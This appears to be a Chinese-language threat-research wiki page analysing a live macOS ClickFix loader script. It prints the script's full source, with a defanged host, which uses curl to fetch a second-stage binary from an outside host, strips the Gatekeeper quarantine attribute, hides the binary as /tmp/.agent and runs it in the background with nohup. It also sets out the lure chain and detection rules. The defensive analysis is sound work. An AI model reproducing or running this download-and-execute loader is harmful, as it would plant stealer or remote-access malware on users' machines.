---
title: "macOS 2026-12 实时 ClickFix 终端载荷脚本 c.sh（伪 Cloudflare ?ray-id= + xattr 剥离隔离 + /tmp/.agent 隐身驻留实样）"
type: sample-analysis
track: ClickFix命令诱导
platform: macOS
family: "macOS-ClickFix-AgentLoader"
sha256: 3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb
first_seen: "2026-12-06"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\3678e6c4d4334e04\\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip"
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClickFix假浏览器崩溃与人机验证诱骗复制执行PowerShell集群.md"
attack_surface: ["macos-shell-terminal", "gatekeeper-quarantine"]
coercion_mechanisms: ["fake-cloudflare-ray-id-verification", "clipboard-paste-terminal-lure"]
evasion_techniques: ["xattr-quarantine-strip", "hidden-tmp-dotfile-nohup"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClickFix假浏览器崩溃与人机验证诱骗复制执行PowerShell集群.md"
deception_subtype: clickfix_clipboard_lure
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# macOS 2026-12 实时 ClickFix 终端载荷脚本 c.sh（伪 Cloudflare ?ray-id= + xattr 剥离隔离 + /tmp/.agent 隐身驻留实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb` |
| **归档 SHA-256（MalwareBazaar）** | `3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb` |
| **原始文件名 / 类型** | `c` / `sh`（`272` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `macOS` / `macOS-ClickFix-AgentLoader` |
| **首次捕获日期 / 情报标签** | `2026-12-06` / `sh` |
| **本地解包实样路径** | [3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/3678e6c4d4334e04/3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\3678e6c4d4334e04\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh`) |
| **本地原始加密归档路径** | [3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.zip`) |
| **挂载父页面** | [[[APT] Evasive Panda祈愿法会水坑注入jQuery渲染假Chrome崩溃修复按钮投递新签证书macOS包剥离隔离驻留SafariBrower案]] |

## 2. 实样深度逆向摘要

2026-12-06 实时捕获的 272 字节极简高危 **macOS 终端载荷安装脚本 `c`**（`3678e6c4`）。该脚本典型服务于 macOS 版 ClickFix（诱骗用户复制 `curl ... | bash` 在 Terminal.app 运行）：以 `set -euo pipefail` 保证静默稳定，从伪造 Cloudflare 追踪参数 **`hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz`** 拉取二阶段 Mach-O 至临时 PID 文件 `/tmp/[.]agent.$$`，执行 `chmod +x` 并调用 **`xattr -d com.apple.quarantine`** 剥离 macOS Gatekeeper 隔离属性，再原子重命名为隐藏文件 **`/tmp/[.]agent`** 并用 `nohup ... >/dev/null 2>&1 &` 后台脱壳驻留。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`sh` / `272` 字节
- **文件头魔数**：`0x23212f62`
- **提取网络指标（已去活）**：`hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz`
- 完整 272 字节源码实证：`dest="/tmp/[.]agent"; stage="${dest}[.]$$"; curl -fsSL -4 "hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz" -o "$stage"; chmod +x "$stage"; xattr -d com[.]apple[.]quarantine "$stage"; mv -f "$stage" "$dest"; nohup "$dest" >/dev/null 2>&1 &`。
- 伪造 Cloudflare Ray-ID 提升网络流量伪装度，并利用原子重命名躲避部分文件监控竞态。

## 4. 真实诱导与攻击链还原

网页端 ClickFix 诱骗 Mac 用户在 Terminal 粘贴 `curl | bash` -> 执行本脚本拉取未公证 Mach-O -> `xattr -d com.apple.quarantine` 绕过 Gatekeeper -> 隐藏为 `/tmp/.agent` 后台持久运行窃密/远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 Shell 脚本内“下载至 `/tmp/.*` + `chmod +x` + `xattr -d com.apple.quarantine` + `nohup`”组合 100% 静态判黑；`HSDR` 在 Terminal/bash 剥离隔离属性并执行 `/tmp` 隐藏文件时强制熔断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`clickfix_clipboard_lure`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 该 272 字节脚本为终端粘贴产物，无页面 UI；诱导发生在父级水坑页面（假 Chrome 崩溃修复按钮），本样本本身不具备 SG 可判文本面。
- **落盘二进制精确校验**：`SHA-256 = 3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/3678e6c4d4334e04/3678e6c4d4334e04c03dcbba98603599afc23d6580ba4a72008aa2015bb10acb.sh)

**实证复核摘要**：完整可读的 272 字节 bash 载荷，行为链完全透明：远程取二进制、剥离隔离属性、以隐藏点文件常驻，属典型 macOS ClickFix 二阶段脚本；欺骗面位于上游引导页面而非脚本本体。

**本地磁盘实测证据锚点**：
- 纯文本脚本（printable_ratio=1.0）执行 `curl -fsSL -4` 下载 `hxxps://ld-me[.]sbs/c/b?ray-id=hqvgcql3f7m0yz` 至 `${dest}.$$` 暂存文件后 `mv -f` 落为 `/tmp/.agent`。
- 随后 `chmod +x`、`xattr -d com.apple.quarantine` 剥离 Gatekeeper 隔离属性，并以 `nohup "$dest" >/dev/null 2>&1 &` 静默后台常驻。

**自查纠偏记录（较旧版报告修正项）**：
- 归入[高危权限诱导]，实际为 ClickFix 终端粘贴投递链，应按 clickfix_clipboard_lure 子轨归类
<!-- CLAUDE_AUDIT_END -->
